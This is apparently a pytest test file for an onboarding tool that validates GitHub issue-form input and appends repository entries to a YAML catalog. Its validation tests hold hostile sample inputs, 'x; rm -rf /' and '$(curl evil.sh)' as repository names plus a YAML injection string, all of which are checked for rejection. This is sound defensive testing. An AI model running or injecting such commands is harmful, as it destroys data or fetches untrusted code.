from pathlib import Path

import pytest
import yaml

from tools import onboard
from tools.onboard import OnboardingError, append_entry, build_entry, parse_issue_form

TEAMS = {"platform", "radar-software", "security"}


def form(**overrides: str) -> str:
    values = {
        "Repository name": "radar-tracker",
        "Description": "Tracks things.",
        "Owner team": "radar-software",
        "Visibility": "public",
        "Classification": "open",
        "Deploys to AWS": "no",
        "Read-only teams": "security",
    }
    values.update(overrides)
    return "\n\n".join(f"### {k}\n\n{v}" for k, v in values.items())


def entry(**overrides: str) -> dict:
    return build_entry(parse_issue_form(form(**overrides)), TEAMS, existing=set())


def test_parse_issue_form_handles_crlf_and_multiline():
    body = (
        "### Repository name\r\n\r\nabc-def\r\n\r\n### Description\r\n\r\nline one\r\nline two\r\n"
    )
    assert parse_issue_form(body) == {
        "Repository name": "abc-def",
        "Description": "line one\nline two",
    }


def test_valid_form_builds_entry():
    assert entry() == {
        "name": "radar-tracker",
        "description": "Tracks things.",
        "owner_team": "radar-software",
        "visibility": "public",
        "classification": "open",
        "aws_deploy": False,
        "readers": ["security"],
    }


def test_no_response_readers_becomes_empty_list():
    assert entry(**{"Read-only teams": "_No response_"})["readers"] == []


def test_description_is_flattened_and_capped():
    result = entry(Description="a\nb   c" + "x" * 300)
    assert "\n" not in result["description"]
    assert len(result["description"]) == 200


@pytest.mark.parametrize(
    "overrides, message",
    [
        ({"Repository name": "Bad_Name"}, "invalid repository name"),
        ({"Repository name": "x; rm -rf /"}, "invalid repository name"),
        ({"Repository name": "$(curl evil.sh)"}, "invalid repository name"),
        ({"Owner team": "ghost"}, "unknown team"),
        ({"Visibility": "internal"}, "invalid visibility"),
        ({"Classification": "secret"}, "invalid classification"),
        ({"Deploys to AWS": "maybe"}, "invalid 'Deploys to AWS'"),
        ({"Read-only teams": "security, ghost"}, "unknown reader team"),
        ({"Description": "_No response_"}, "description is required"),
    ],
)
def test_invalid_input_is_rejected(overrides, message):
    with pytest.raises(OnboardingError, match=message):
        entry(**overrides)


def test_existing_repository_is_rejected():
    with pytest.raises(OnboardingError, match="already in the catalog"):
        build_entry(parse_issue_form(form()), TEAMS, existing={"radar-tracker"})


def test_missing_field_is_rejected():
    with pytest.raises(OnboardingError, match="missing field"):
        build_entry(parse_issue_form("### Repository name\n\nabc"), TEAMS, set())


def test_yaml_injection_in_description_stays_a_string(tmp_path: Path):
    repos = tmp_path / "repositories.yaml"
    repos.write_text("# comment kept\nrepositories:\n  - name: existing\n")
    hostile = entry(Description="x\nvisibility: public\n- name: evil")
    append_entry(repos, hostile)
    text = repos.read_text()
    assert text.startswith("# comment kept\n")
    parsed = yaml.safe_load(text)["repositories"]
    assert [r["name"] for r in parsed] == ["existing", "radar-tracker"]
    assert parsed[1]["description"] == "x visibility: public - name: evil"


def test_main_appends_and_writes_output(tmp_path: Path, monkeypatch):
    (tmp_path / "teams.yaml").write_text(
        yaml.safe_dump({"teams": [{"name": t} for t in sorted(TEAMS)]})
    )
    (tmp_path / "repositories.yaml").write_text("repositories:\n  - name: existing\n")
    out = tmp_path / "out"
    monkeypatch.setenv("ISSUE_BODY", form())
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    assert onboard.main(["x", str(tmp_path)]) == 0
    assert "name=radar-tracker" in out.read_text()
    catalog = yaml.safe_load((tmp_path / "repositories.yaml").read_text())
    names = [r["name"] for r in catalog["repositories"]]
    assert names == ["existing", "radar-tracker"]


def test_main_rejects_and_reports_error(tmp_path: Path, monkeypatch):
    (tmp_path / "teams.yaml").write_text(yaml.safe_dump({"teams": [{"name": "platform"}]}))
    (tmp_path / "repositories.yaml").write_text("repositories:\n")
    out = tmp_path / "out"
    monkeypatch.setenv("ISSUE_BODY", form(**{"Owner team": "ghost"}))
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    assert onboard.main(["x", str(tmp_path)]) == 1
    assert out.read_text().startswith("error=")
